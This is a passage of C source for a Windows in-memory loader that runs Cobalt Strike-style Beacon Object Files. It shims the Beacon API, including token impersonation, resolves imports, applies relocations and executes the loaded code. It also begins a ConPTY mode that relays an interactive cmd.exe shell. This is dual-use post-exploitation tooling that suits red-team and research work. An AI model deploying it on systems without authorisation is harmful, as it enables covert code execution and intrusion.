    if (g_bof_out.len + (size_t)len > 16u * 1024u * 1024u) return;
    if (g_bof_out.len + (size_t)len + 1u > g_bof_out.cap) {
        size_t ncap = g_bof_out.cap ? g_bof_out.cap * 2u : 4096u;
        while (ncap < g_bof_out.len + (size_t)len + 1u) ncap *= 2u;
        char *nb = (char *)realloc(g_bof_out.buf, ncap);
        if (!nb) return;
        g_bof_out.buf = nb;
        g_bof_out.cap = ncap;
    }
    memcpy(g_bof_out.buf + g_bof_out.len, data, (size_t)len);
    g_bof_out.len += (size_t)len;
    g_bof_out.buf[g_bof_out.len] = '\0';
}

static void shim_BeaconDataParse(beacon_datap_t *parser, char *buffer, int size) {
    if (!parser) return;
    ZeroMemory(parser, sizeof(*parser));
    if (!buffer || size <= 0) return;
    parser->original = buffer;
    if (size >= 4) {
        uint32_t packed_len = rd_le32((const uint8_t *)buffer);
        int avail = size - 4;
        parser->buffer = buffer + 4;
        parser->length = (packed_len <= (uint32_t)avail) ? (int)packed_len : avail;
        parser->size = parser->length;
    } else {
        parser->buffer = buffer;
        parser->length = size;
        parser->size = size;
    }
}

static int shim_BeaconDataInt(beacon_datap_t *parser) {
    if (!parser || !parser->buffer || parser->length < 4) return 0;
    uint32_t v = rd_le32((const uint8_t *)parser->buffer);
    parser->buffer += 4;
    parser->length -= 4;
    return (int)v;
}

static short shim_BeaconDataShort(beacon_datap_t *parser) {
    if (!parser || !parser->buffer || parser->length < 2) return 0;
    uint16_t v = rd_le16((const uint8_t *)parser->buffer);
    parser->buffer += 2;
    parser->length -= 2;
    return (short)v;
}

static int shim_BeaconDataLength(beacon_datap_t *parser) {
    return parser ? parser->length : 0;
}

static char *shim_BeaconDataExtract(beacon_datap_t *parser, int *size) {
    if (size) *size = 0;
    if (!parser || !parser->buffer || parser->length < 4) return NULL;
    uint32_t sz = rd_le32((const uint8_t *)parser->buffer);
    parser->buffer += 4;
    parser->length -= 4;
    if (sz > (uint32_t)parser->length) {
        return NULL;
    }
    char *out = parser->buffer;
    parser->buffer += sz;
    parser->length -= (int)sz;
    if (size) *size = (int)sz;
    return out;
}

static void shim_BeaconOutput(int type, const char *data, int len) {
    (void)type;
    bof_out_append(data, len);
}

static void shim_BeaconPrintf(int type, const char *fmt, ...) {
    (void)type;
    if (!fmt) return;
    char stack_buf[4096];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(stack_buf, sizeof(stack_buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if ((size_t)n < sizeof(stack_buf)) {
        bof_out_append(stack_buf, n);
        return;
    }
    char *dyn = (char *)malloc((size_t)n + 1u);
    if (!dyn) return;
    va_start(ap, fmt);
    vsnprintf(dyn, (size_t)n + 1u, fmt, ap);
    va_end(ap);
    bof_out_append(dyn, n);
    free(dyn);
}

static void shim_BeaconFormatAlloc(beacon_formatp_t *format, int maxsz) {
    if (!format) return;
    ZeroMemory(format, sizeof(*format));
    if (maxsz <= 0) maxsz = 256;
    format->original = (char *)calloc(1, (size_t)maxsz);
    format->buffer = format->original;
    format->size = format->original ? maxsz : 0;
    format->length = 0;
}

static void shim_BeaconFormatReset(beacon_formatp_t *format) {
    if (!format || !format->original) return;
    memset(format->original, 0, (size_t)format->size);
    format->buffer = format->original;
    format->length = 0;
}

static void shim_BeaconFormatFree(beacon_formatp_t *format) {
    if (!format) return;
    free(format->original);
    ZeroMemory(format, sizeof(*format));
}

static void shim_BeaconFormatAppend(beacon_formatp_t *format, const char *text, int len) {
    if (!format || !format->buffer || !text || len <= 0) return;
    int rem = format->size - format->length;
    if (rem <= 0) return;
    int cp = len < rem ? len : rem;
    memcpy(format->buffer, text, (size_t)cp);
    format->buffer += cp;
    format->length += cp;
}

static void shim_BeaconFormatPrintf(beacon_formatp_t *format, const char *fmt, ...) {
    if (!format || !format->buffer || !fmt) return;
    int rem = format->size - format->length;
    if (rem <= 1) return;
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(format->buffer, (size_t)rem, fmt, ap);
    va_end(ap);
    if (n > 0) {
        int adv = (n < rem) ? n : (rem - 1);
        format->buffer += adv;
        format->length += adv;
    }
}

static char *shim_BeaconFormatToString(beacon_formatp_t *format, int *size) {
    if (size) *size = format ? format->length : 0;
    return format ? format->original : NULL;
}

static void shim_BeaconFormatInt(beacon_formatp_t *format, int value) {
    if (!format || !format->buffer || format->size - format->length < 4) return;
    uint8_t tmp[4];
    hlp_write_be32(tmp, (uint32_t)value);
    shim_BeaconFormatAppend(format, (const char *)tmp, 4);
}

static BOOL shim_BeaconUseToken(HANDLE token) {
    if (!g_api.SetThreadToken) return FALSE;
    return g_api.SetThreadToken(NULL, token);
}

static void shim_BeaconRevertToken(void) {
    if (g_api.RevertToSelf) (void)g_api.RevertToSelf();
}

static BOOL shim_BeaconIsAdmin(void) {
    if (!g_api.OpenProcessToken || !g_api.GetTokenInformation) return FALSE;
    HANDLE tok = NULL;
    if (!g_api.OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return FALSE;
    DWORD elev = 0;
    DWORD need = 0;
    BOOL ok = g_api.GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)TokenElevation, &elev, sizeof(elev), &need);
    CloseHandle(tok);
    return ok && elev != 0;
}

static void shim_BeaconGetSpawnTo(BOOL x86, char *buffer, int length) {
    if (!buffer || length <= 0) return;
    const char *path = x86 ? "C:\\Windows\\SysWOW64\\rundll32.exe" : "C:\\Windows\\System32\\rundll32.exe";
    snprintf(buffer, (size_t)length, "%s", path);
}

static void shim_BeaconInjectProcess(HANDLE hProc, int pid, char *payload, int p_len, int p_offset, char *arg, int a_len) {
    (void)hProc; (void)pid; (void)payload; (void)p_len; (void)p_offset; (void)arg; (void)a_len;
}

static void shim_BeaconInjectTemporaryProcess(PROCESS_INFORMATION *pInfo, char *payload, int p_len, int p_offset, char *arg, int a_len) {
    (void)pInfo; (void)payload; (void)p_len; (void)p_offset; (void)arg; (void)a_len;
}

static void shim_BeaconCleanupProcess(PROCESS_INFORMATION *pInfo) {
    if (!pInfo) return;
    if (pInfo->hThread) { CloseHandle(pInfo->hThread); pInfo->hThread = NULL; }
    if (pInfo->hProcess) { CloseHandle(pInfo->hProcess); pInfo->hProcess = NULL; }
}

static BOOL shim_toWideChar(const char *src, wchar_t *dst, int max) {
    if (!src || !dst || max <= 0) return FALSE;
    int r = MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, max);
    if (r <= 0) r = MultiByteToWideChar(CP_ACP, 0, src, -1, dst, max);
    return r > 0;
}

static BOOL shim_BeaconAddValue(const char *key, void *ptr) {
    if (!key) return FALSE;
    for (size_t i = 0; i < 64; i++) {
        if (g_bof_kv[i].key && strcmp(g_bof_kv[i].key, key) == 0) {
            g_bof_kv[i].val = ptr;
            return TRUE;
        }
    }
    for (size_t i = 0; i < 64; i++) {
        if (!g_bof_kv[i].key) {
            g_bof_kv[i].key = _strdup(key);
            g_bof_kv[i].val = ptr;
            return g_bof_kv[i].key != NULL;
        }
    }
    return FALSE;
}

static void *shim_BeaconGetValue(const char *key) {
    if (!key) return NULL;
    for (size_t i = 0; i < 64; i++) {
        if (g_bof_kv[i].key && strcmp(g_bof_kv[i].key, key) == 0) return g_bof_kv[i].val;
    }
    return NULL;
}

static BOOL shim_BeaconRemoveValue(const char *key) {
    if (!key) return FALSE;
    for (size_t i = 0; i < 64; i++) {
        if (g_bof_kv[i].key && strcmp(g_bof_kv[i].key, key) == 0) {
            free(g_bof_kv[i].key);
            g_bof_kv[i].key = NULL;
            g_bof_kv[i].val = NULL;
            return TRUE;
        }
    }
    return FALSE;
}

static void shim_chkstk(void) {}

static void *resolve_beacon_or_crt_symbol(const char *name) {
    static const struct {
        const char *name;
        void *addr;
    } table[] = {
        { "BeaconDataParse", (void *)(uintptr_t)shim_BeaconDataParse },
        { "BeaconDataInt", (void *)(uintptr_t)shim_BeaconDataInt },
        { "BeaconDataShort", (void *)(uintptr_t)shim_BeaconDataShort },
        { "BeaconDataLength", (void *)(uintptr_t)shim_BeaconDataLength },
        { "BeaconDataExtract", (void *)(uintptr_t)shim_BeaconDataExtract },
        { "BeaconOutput", (void *)(uintptr_t)shim_BeaconOutput },
        { "BeaconPrintf", (void *)(uintptr_t)shim_BeaconPrintf },
        { "BeaconFormatAlloc", (void *)(uintptr_t)shim_BeaconFormatAlloc },
        { "BeaconFormatReset", (void *)(uintptr_t)shim_BeaconFormatReset },
        { "BeaconFormatFree", (void *)(uintptr_t)shim_BeaconFormatFree },
        { "BeaconFormatAppend", (void *)(uintptr_t)shim_BeaconFormatAppend },
        { "BeaconFormatPrintf", (void *)(uintptr_t)shim_BeaconFormatPrintf },
        { "BeaconFormatToString", (void *)(uintptr_t)shim_BeaconFormatToString },
        { "BeaconFormatInt", (void *)(uintptr_t)shim_BeaconFormatInt },
        { "BeaconUseToken", (void *)(uintptr_t)shim_BeaconUseToken },
        { "BeaconRevertToken", (void *)(uintptr_t)shim_BeaconRevertToken },
        { "BeaconIsAdmin", (void *)(uintptr_t)shim_BeaconIsAdmin },
        { "BeaconGetSpawnTo", (void *)(uintptr_t)shim_BeaconGetSpawnTo },
        { "BeaconInjectProcess", (void *)(uintptr_t)shim_BeaconInjectProcess },
        { "BeaconInjectTemporaryProcess", (void *)(uintptr_t)shim_BeaconInjectTemporaryProcess },
        { "BeaconCleanupProcess", (void *)(uintptr_t)shim_BeaconCleanupProcess },
        { "toWideChar", (void *)(uintptr_t)shim_toWideChar },
        { "BeaconAddValue", (void *)(uintptr_t)shim_BeaconAddValue },
        { "BeaconGetValue", (void *)(uintptr_t)shim_BeaconGetValue },
        { "BeaconRemoveValue", (void *)(uintptr_t)shim_BeaconRemoveValue },
        { "memset", (void *)(uintptr_t)memset },
        { "memcpy", (void *)(uintptr_t)memcpy },
        { "memmove", (void *)(uintptr_t)memmove },
        { "memcmp", (void *)(uintptr_t)memcmp },
        { "strlen", (void *)(uintptr_t)strlen },
        { "strcmp", (void *)(uintptr_t)strcmp },
        { "strncmp", (void *)(uintptr_t)strncmp },
        { "strcpy", (void *)(uintptr_t)strcpy },
        { "snprintf", (void *)(uintptr_t)snprintf },
        { "vsnprintf", (void *)(uintptr_t)vsnprintf },
        { "malloc", (void *)(uintptr_t)malloc },
        { "free", (void *)(uintptr_t)free },
        { "calloc", (void *)(uintptr_t)calloc },
        { "realloc", (void *)(uintptr_t)realloc },
        { "__chkstk", (void *)(uintptr_t)shim_chkstk },
        { "___chkstk_ms", (void *)(uintptr_t)shim_chkstk },
        { "_chkstk", (void *)(uintptr_t)shim_chkstk }
    };
    for (size_t i = 0; i < sizeof(table) / sizeof(table[0]); i++) {
        if (strcmp(name, table[i].name) == 0) {
            return table[i].addr;
        }
    }
    return NULL;
}

static void *resolve_coff_external_symbol(const char *raw_name, int *out_is_imp) {
    *out_is_imp = 0;
    const char *s = raw_name;
    if (strncmp(s, "__imp_", 6) == 0) {
        *out_is_imp = 1;
        s += 6;
    }
#if !defined(_WIN64)
    if (s[0] == '_') {
        s += 1;
    }
#endif

    char clean[512];
    snprintf(clean, sizeof(clean), "%s", s);
#if !defined(_WIN64)
    char *at = strchr(clean, '@');
    if (at && at != clean) {
        /* Try full name first, then strip @N stdcall suffix if needed */
        void *direct = resolve_beacon_or_crt_symbol(clean);
        if (direct) return direct;
    }
#endif

    void *builtin = resolve_beacon_or_crt_symbol(clean);
    if (builtin) return builtin;

    char *dollar = strchr(clean, '$');
    if (dollar) {
        *dollar = '\0';
        const char *lib_name = clean;
        const char *func_name = dollar + 1;
        char dll_buf[280];
        if (strchr(lib_name, '.') == NULL) {
            snprintf(dll_buf, sizeof(dll_buf), "%s.dll", lib_name);
        } else {
            snprintf(dll_buf, sizeof(dll_buf), "%s", lib_name);
        }
        HMODULE mod = LoadLibraryA(dll_buf);
        if (!mod) return NULL;
        FARPROC p = GetProcAddress(mod, func_name);
#if !defined(_WIN64)
        if (!p) {
            char *at2 = strchr((char *)func_name, '@');
            if (at2) {
                *at2 = '\0';
                p = GetProcAddress(mod, func_name);
            }
        }
#endif
        return (void *)(uintptr_t)p;
    }

#if !defined(_WIN64)
    char *at_strip = strchr(clean, '@');
    if (at_strip) *at_strip = '\0';
    builtin = resolve_beacon_or_crt_symbol(clean);
    if (builtin) return builtin;
#endif

    static const char *const fallback_dlls[] = {
        "kernel32.dll", "ntdll.dll", "advapi32.dll", "user32.dll",
        "ws2_32.dll", "iphlpapi.dll", "msvcrt.dll", "netapi32.dll",
        "ole32.dll", "shell32.dll"
    };
    for (size_t i = 0; i < sizeof(fallback_dlls) / sizeof(fallback_dlls[0]); i++) {
        HMODULE mod = LoadLibraryA(fallback_dlls[i]);
        if (!mod) continue;
        FARPROC p = GetProcAddress(mod, clean);
        if (p) return (void *)(uintptr_t)p;
    }
    return NULL;
}

static size_t align_page_sz(size_t n) {
    return (n + 4095u) & ~(size_t)4095u;
}

typedef void (*bof_entry_fn_t)(char *, int);

static int run_bof(const uint8_t *payload, uint32_t payload_len, const char *entry_name, const uint8_t *bof_args, uint32_t bof_args_len, uint32_t sec_flags) {
    init_win_apis();
    if (payload_len < 20u) {
        fprintf(stderr, "HLP_ERR:invalid_payload:COFF smaller than header\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    uint16_t machine = rd_le16(payload + 0);
    if (machine != EXPECTED_MACHINE) {
        fprintf(stderr, "HLP_ERR:pe_arch_mismatch:coff machine=0x%04x expected=0x%04x\n",
                (unsigned)machine, (unsigned)EXPECTED_MACHINE);
        return HLP_EXIT_ARCH;
    }
    uint16_t nsec = rd_le16(payload + 2);
    uint32_t sym_off = rd_le32(payload + 8);
    uint32_t nsym = rd_le32(payload + 12);
    uint16_t opt_sz = rd_le16(payload + 16);

    if (nsec == 0 || nsec > 256u || nsym == 0 || nsym > 65536u) {
        fprintf(stderr, "HLP_ERR:invalid_payload:invalid COFF section/symbol counts\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    uint64_t sec_table_off = 20u + (uint64_t)opt_sz;
    uint64_t sec_table_bytes = (uint64_t)nsec * 40u;
    uint64_t sym_table_bytes = (uint64_t)nsym * 18u;
    if (!range_ok(sec_table_off, sec_table_bytes, payload_len) ||
        !range_ok((uint64_t)sym_off, sym_table_bytes + 4u, payload_len)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:COFF tables out of bounds\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    const uint8_t *strtab = payload + sym_off + sym_table_bytes;
    uint32_t strtab_sz = rd_le32(strtab);
    if (strtab_sz < 4u || !range_ok((uint64_t)sym_off + sym_table_bytes, (uint64_t)strtab_sz, payload_len)) {
        fprintf(stderr, "HLP_ERR:invalid_payload:COFF string table out of bounds\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }

    typedef struct {
        size_t offset;
        size_t map_size;
        uint32_t raw_size;
        uint32_t raw_ptr;
        uint32_t rel_ptr;
        uint16_t nrel;
        uint32_t chars;
    } coff_sec_t;

    coff_sec_t *secs = (coff_sec_t *)calloc(nsec, sizeof(coff_sec_t));
    if (!secs) return HLP_EXIT_MEM_PROT;

    size_t cursor = 0;
    for (uint16_t i = 0; i < nsec; i++) {
        const uint8_t *sh = payload + (size_t)sec_table_off + (size_t)i * 40u;
        uint32_t vsize = rd_le32(sh + 8);
        uint32_t raw_sz = rd_le32(sh + 16);
        uint32_t raw_ptr = rd_le32(sh + 20);
        uint32_t rel_ptr = rd_le32(sh + 24);
        uint16_t nrel = rd_le16(sh + 32);
        uint32_t chars = rd_le32(sh + 36);
        if (raw_ptr != 0 && raw_sz > 0 && !range_ok(raw_ptr, raw_sz, payload_len)) {
            free(secs);
            fprintf(stderr, "HLP_ERR:invalid_payload:COFF section %u raw data out of bounds\n", (unsigned)i);
            return HLP_EXIT_BAD_PAYLOAD;
        }
        if (nrel > 0 && !range_ok(rel_ptr, (uint64_t)nrel * 10u, payload_len)) {
            free(secs);
            fprintf(stderr, "HLP_ERR:invalid_payload:COFF section %u relocs out of bounds\n", (unsigned)i);
            return HLP_EXIT_BAD_PAYLOAD;
        }
        size_t alloc_sz = raw_sz > vsize ? raw_sz : vsize;
        if (alloc_sz == 0) alloc_sz = 16u;
        secs[i].offset = cursor;
        secs[i].map_size = align_page_sz(alloc_sz);
        secs[i].raw_size = raw_sz;
        secs[i].raw_ptr = raw_ptr;
        secs[i].rel_ptr = rel_ptr;
        secs[i].nrel = nrel;
        secs[i].chars = chars;
        cursor += secs[i].map_size;
    }

    size_t comm_total_size = 0;
    for (uint32_t i = 0; i < nsym; i++) {
        const uint8_t *sym = payload + sym_off + (size_t)i * 18u;
        uint32_t val = rd_le32(sym + 8);
        int16_t sec_num = (int16_t)rd_le16(sym + 12);
        uint8_t storage = sym[16];
        uint8_t naux = sym[17];
        if (sec_num == 0 && storage == IMAGE_SYM_CLASS_EXTERNAL && val != 0) {
            if (val > 16u * 1024u * 1024u || comm_total_size > 32u * 1024u * 1024u) {
                free(secs);
                fprintf(stderr, "HLP_ERR:invalid_payload:COFF common symbol too large\n");
                return HLP_EXIT_BAD_PAYLOAD;
            }
            size_t csz = ((size_t)val + 15u) & ~(size_t)15u;
            comm_total_size += csz;
        }
        i += naux;
    }

    size_t comm_offset = cursor;
    size_t comm_map_size = comm_total_size > 0 ? align_page_sz(comm_total_size) : 0u;
    cursor += comm_map_size;

    size_t got_offset = cursor;
    size_t got_size = align_page_sz((size_t)nsym * sizeof(void *));
    cursor += got_size;

    size_t tramp_offset = cursor;
    size_t tramp_size = align_page_sz((size_t)nsym * 16u);
    cursor += tramp_size;

    uint8_t *block = (uint8_t *)VirtualAlloc(NULL, cursor, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!block) {
        free(secs);
        fprintf(stderr, "HLP_ERR:mem_protect:BOF VirtualAlloc failed err=%lu\n", GetLastError());
        return HLP_EXIT_MEM_PROT;
    }

    for (uint16_t i = 0; i < nsec; i++) {
        if (secs[i].raw_ptr != 0 && secs[i].raw_size > 0) {
            memcpy(block + secs[i].offset, payload + secs[i].raw_ptr, secs[i].raw_size);
        }
    }

    void **got = (void **)(block + got_offset);
    uint8_t *tramps = block + tramp_offset;
    uintptr_t *sym_targets = (uintptr_t *)calloc(nsym, sizeof(uintptr_t));
    if (!sym_targets) {
        VirtualFree(block, 0, MEM_RELEASE);
        free(secs);
        return HLP_EXIT_MEM_PROT;
    }

    const char *want_entry = (entry_name && entry_name[0] != '\0') ? entry_name : "go";
    bof_entry_fn_t entry_fn = NULL;
    size_t tramp_idx = 0;
    size_t got_idx = 0;
    size_t comm_cursor = 0;
    int bof_err = 0;

    for (uint32_t i = 0; i < nsym; i++) {
        const uint8_t *sym = payload + sym_off + (size_t)i * 18u;
        uint32_t val = rd_le32(sym + 8);
        int16_t sec_num = (int16_t)rd_le16(sym + 12);
        uint8_t storage = sym[16];
        uint8_t naux = sym[17];

        char short_name[9];
        const char *sname = NULL;
        if (rd_le32(sym + 0) != 0) {
            memcpy(short_name, sym, 8);
            short_name[8] = '\0';
            sname = short_name;
        } else {
            uint32_t soff = rd_le32(sym + 4);
            if (soff < 4u || soff >= strtab_sz || !memchr(strtab + soff, '\0', strtab_sz - soff)) {
                fprintf(stderr, "HLP_ERR:invalid_payload:COFF symbol name out of bounds\n");
                bof_err = HLP_EXIT_BAD_PAYLOAD;
                break;
            }
            sname = (const char *)(strtab + soff);
        }

        if (sec_num > 0 && (uint16_t)sec_num <= nsec) {
            uintptr_t addr = (uintptr_t)(block + secs[sec_num - 1].offset + val);
            sym_targets[i] = addr;
            if (storage == IMAGE_SYM_CLASS_EXTERNAL) {
                if (strcmp(sname, want_entry) == 0) {
                    entry_fn = (bof_entry_fn_t)addr;
                }
#if !defined(_WIN64)
                else if (sname[0] == '_' && strcmp(sname + 1, want_entry) == 0) {
                    entry_fn = (bof_entry_fn_t)addr;
                }
#endif
            }
        } else if (sec_num == 0 && storage == IMAGE_SYM_CLASS_EXTERNAL) {
            if (val != 0) {
                /* Common uninitialized variable allocated inside contiguous block */
                size_t csz = ((size_t)val + 15u) & ~(size_t)15u;
                sym_targets[i] = (uintptr_t)(block + comm_offset + comm_cursor);
                comm_cursor += csz;
            } else {
                int is_imp = 0;
                void *ext_addr = resolve_coff_external_symbol(sname, &is_imp);
                if (!ext_addr) {
                    fprintf(stderr, "HLP_ERR:bof_symbol_unresolved:%s\n", sname);
                    bof_err = HLP_EXIT_BOF_ERROR;
                    break;
                }
                if (is_imp) {
                    got[got_idx] = ext_addr;
                    sym_targets[i] = (uintptr_t)&got[got_idx];
                    got_idx++;
                } else {
#if defined(_WIN64)
                    /* Emit 14-byte JMP [RIP+0] trampoline inside contiguous region */
                    uint8_t *t = tramps + tramp_idx * 16u;
                    t[0] = 0xFF; t[1] = 0x25; t[2] = 0; t[3] = 0; t[4] = 0; t[5] = 0;
                    wr_le64(t + 6, (uint64_t)(uintptr_t)ext_addr);
                    sym_targets[i] = (uintptr_t)t;
                    tramp_idx++;
#else
                    (void)tramps; (void)tramp_idx;
                    sym_targets[i] = (uintptr_t)ext_addr;
#endif
                }
            }
        }
        i += naux;
    }

    if (bof_err != 0) {
        free(sym_targets);
        VirtualFree(block, 0, MEM_RELEASE);
        free(secs);
        return bof_err;
    }
    if (!entry_fn) {
        fprintf(stderr, "HLP_ERR:bof_entry_not_found:%s\n", want_entry);
        free(sym_targets);
        VirtualFree(block, 0, MEM_RELEASE);
        free(secs);
        return HLP_EXIT_BOF_ERROR;
    }

    /* Apply relocations */
    for (uint16_t i = 0; i < nsec; i++) {
        uint8_t *sec_mem = block + secs[i].offset;
        for (uint16_t r = 0; r < secs[i].nrel; r++) {
            const uint8_t *rel = payload + secs[i].rel_ptr + (size_t)r * 10u;
            uint32_t r_va = rd_le32(rel + 0);
            uint32_t r_sym = rd_le32(rel + 4);
            uint16_t r_type = rd_le16(rel + 8);
            if (r_sym >= nsym || r_va + 8u > secs[i].map_size) {
                fprintf(stderr, "HLP_ERR:invalid_payload:COFF relocation out of bounds\n");
                free(sym_targets);
                VirtualFree(block, 0, MEM_RELEASE);
                free(secs);
                return HLP_EXIT_BAD_PAYLOAD;
            }
            uint8_t *loc = sec_mem + r_va;
            uintptr_t target = sym_targets[r_sym];
#if defined(_WIN64)
            if (r_type == IMAGE_REL_AMD64_ADDR64) {
                uint64_t cur = rd_le64(loc);
                wr_le64(loc, cur + (uint64_t)target);
            } else if (r_type == IMAGE_REL_AMD64_ADDR32NB) {
                uint32_t cur = rd_le32(loc);
                wr_le32(loc, cur + (uint32_t)((uintptr_t)target - (uintptr_t)block));
            } else if (r_type >= IMAGE_REL_AMD64_REL32 && r_type <= IMAGE_REL_AMD64_REL32_5) {
                int64_t disp_extra = (int64_t)(r_type - IMAGE_REL_AMD64_REL32);
                int64_t delta = (int64_t)target - ((int64_t)(uintptr_t)loc + 4 + disp_extra);
                if (delta < -0x80000000LL || delta > 0x7FFFFFFFLL) {
                    fprintf(stderr, "HLP_ERR:bof_reloc_overflow:REL32 delta out of range\n");
                    free(sym_targets);
                    VirtualFree(block, 0, MEM_RELEASE);
                    free(secs);
                    return HLP_EXIT_BOF_ERROR;
                }
                int32_t cur = (int32_t)rd_le32(loc);
                wr_le32(loc, (uint32_t)(cur + (int32_t)delta));
            } else {
                fprintf(stderr, "HLP_ERR:bof_reloc_unsupported:x64 type=0x%04x\n", (unsigned)r_type);
                free(sym_targets);
                VirtualFree(block, 0, MEM_RELEASE);
                free(secs);
                return HLP_EXIT_BOF_ERROR;
            }
#else
            if (r_type == IMAGE_REL_I386_DIR32) {
                uint32_t cur = rd_le32(loc);
                wr_le32(loc, cur + (uint32_t)target);
            } else if (r_type == IMAGE_REL_I386_DIR32NB) {
                uint32_t cur = rd_le32(loc);
                wr_le32(loc, cur + (uint32_t)((uintptr_t)target - (uintptr_t)block));
            } else if (r_type == IMAGE_REL_I386_REL32) {
                int32_t cur = (int32_t)rd_le32(loc);
                int32_t delta = (int32_t)((intptr_t)target - ((intptr_t)loc + 4));
                wr_le32(loc, (uint32_t)(cur + delta));
            } else {
                fprintf(stderr, "HLP_ERR:bof_reloc_unsupported:x86 type=0x%04x\n", (unsigned)r_type);
                free(sym_targets);
                VirtualFree(block, 0, MEM_RELEASE);
                free(secs);
                return HLP_EXIT_BOF_ERROR;
            }
#endif
        }
    }

    /* Enforce strict W^X permissions across sections, GOT, and trampolines */
    int strict_wx = (sec_flags & HLP_SEC_ALLOW_RWX) == 0u;
    int wx_degraded = 0;
    DWORD oldp = 0;
    for (uint16_t i = 0; i < nsec; i++) {
        DWORD prot = section_protect(secs[i].chars, strict_wx, &wx_degraded);
        if (!VirtualProtect(block + secs[i].offset, secs[i].map_size, prot, &oldp)) {
            free(sym_targets);
            VirtualFree(block, 0, MEM_RELEASE);
            free(secs);
            return HLP_EXIT_MEM_PROT;
        }
    }
    if (comm_map_size > 0 && !VirtualProtect(block + comm_offset, comm_map_size, PAGE_READWRITE, &oldp)) {
        free(sym_targets);
        VirtualFree(block, 0, MEM_RELEASE);
        free(secs);
        return HLP_EXIT_MEM_PROT;
    }
    if (!VirtualProtect(block + got_offset, got_size, PAGE_READONLY, &oldp) ||
        !VirtualProtect(block + tramp_offset, tramp_size, PAGE_EXECUTE_READ, &oldp)) {
        free(sym_targets);
        VirtualFree(block, 0, MEM_RELEASE);
        free(secs);
        return HLP_EXIT_MEM_PROT;
    }
    if (wx_degraded) {
        fprintf(stderr, "HLP_META:wx_degraded=1\n");
    }
    FlushInstructionCache(GetCurrentProcess(), block, cursor);

    g_bof_out.len = 0;
    if (g_bof_out.buf) g_bof_out.buf[0] = '\0';

    entry_fn((char *)bof_args, (int)bof_args_len);

    if (g_bof_out.buf && g_bof_out.len > 0) {
        fwrite(g_bof_out.buf, 1, g_bof_out.len, stdout);
        fflush(stdout);
    }

    free(g_bof_out.buf);
    g_bof_out.buf = NULL;
    g_bof_out.len = 0;
    g_bof_out.cap = 0;
    free(sym_targets);
    VirtualFree(block, 0, MEM_RELEASE);
    free(secs);
    return 0;
}

/* ---------- Windows ConPTY Mode (HLP_MODE_PTY = 5) ---------- */

typedef struct {
    char *key;
    char *val;
} win_pty_env_t;

typedef struct {
    uint16_t cols;
    uint16_t rows;
    char *shell;
    char *cwd;
    char *term;
    win_pty_env_t *envs;
    uint16_t env_count;
    uint8_t flags;
} win_pty_spec_t;

static void free_win_pty_spec(win_pty_spec_t *s) {
    if (!s) return;
    free(s->shell);
    free(s->cwd);
    free(s->term);
    if (s->envs) {
        for (uint16_t i = 0; i < s->env_count; i++) {
            free(s->envs[i].key);
            free(s->envs[i].val);
        }
        free(s->envs);
    }
    ZeroMemory(s, sizeof(*s));
}

static int read_u16_str(const uint8_t *buf, size_t len, size_t *off, char **out) {
    if (*off + 2 > len) return -1;
    uint16_t slen = hlp_be16(buf + *off);
    *off += 2;
    if (*off + slen > len) return -1;
    char *s = (char *)malloc((size_t)slen + 1u);
    if (!s) return -1;
    if (slen > 0) memcpy(s, buf + *off, slen);
    s[slen] = '\0';
    *off += slen;
    *out = s;
    return 0;
}

static int parse_win_pty_spec(const uint8_t *buf, size_t len, win_pty_spec_t *out) {
    ZeroMemory(out, sizeof(*out));
    size_t off = 0;
    if (len < 12) return -1;
    out->cols = hlp_be16(buf + off); off += 2;
    out->rows = hlp_be16(buf + off); off += 2;
    if (out->cols == 0) out->cols = 80;
    if (out->rows == 0) out->rows = 24;
    if (out->cols > 500) out->cols = 500;
    if (out->rows > 500) out->rows = 500;
    if (read_u16_str(buf, len, &off, &out->shell) != 0) goto fail;
    if (read_u16_str(buf, len, &off, &out->cwd) != 0) goto fail;
    if (off + 2 > len) goto fail;
    out->env_count = hlp_be16(buf + off); off += 2;
    if (out->env_count > 256u) goto fail;
    if (out->env_count > 0) {
        out->envs = (win_pty_env_t *)calloc(out->env_count, sizeof(win_pty_env_t));
        if (!out->envs) goto fail;
        for (uint16_t i = 0; i < out->env_count; i++) {
            if (read_u16_str(buf, len, &off, &out->envs[i].key) != 0) goto fail;
            if (read_u16_str(buf, len, &off, &out->envs[i].val) != 0) goto fail;
        }
    }
    if (read_u16_str(buf, len, &off, &out->term) != 0) goto fail;
    if (off < len) out->flags = buf[off];
    if (out->shell[0] == '\0') {
        free(out->shell);
        out->shell = _strdup("cmd.exe");
    }
    return 0;
fail:
    free_win_pty_spec(out);
    return -1;
}

static CRITICAL_SECTION g_pty_out_cs;

static void pty_send_frame(uint8_t sub_type, const uint8_t *payload, uint32_t len) {
    uint8_t hdr[5];
    hdr[0] = sub_type;
    hlp_write_be32(hdr + 1, len);
    EnterCriticalSection(&g_pty_out_cs);
    (void)write_exact_fd(_fileno(stdout), hdr, sizeof(hdr));
    if (len > 0 && payload) {
        (void)write_exact_fd(_fileno(stdout), payload, len);
    }
    LeaveCriticalSection(&g_pty_out_cs);
}

typedef struct {
    HANDLE pipe;
} pty_drain_ctx_t;

typedef struct {
    CRITICAL_SECTION io_cs;
    HANDLE hPC;
    HANDLE hPipeInWrite;
    HANDLE hProcess;
    HANDLE stdin_eof_evt;
    int using_conpty;
    volatile LONG closed;
    volatile LONG child_exited;
} pty_stdin_ctx_t;

static DWORD WINAPI pty_pipe_reader_thread(LPVOID arg) {
    pty_drain_ctx_t *ctx = (pty_drain_ctx_t *)arg;
    uint8_t buf[16384];
    DWORD got = 0;
    while (ReadFile(ctx->pipe, buf, sizeof(buf), &got, NULL) && got > 0) {
        pty_send_frame(HLP_PTY_OUTPUT, buf, (uint32_t)got);
    }
    return 0;
}

static DWORD WINAPI pty_stdin_reader_thread(LPVOID arg) {
    pty_stdin_ctx_t *ctx = (pty_stdin_ctx_t *)arg;
    for (;;) {
        uint8_t fh[5];
        if (read_exact(fh, sizeof(fh)) != 0) {
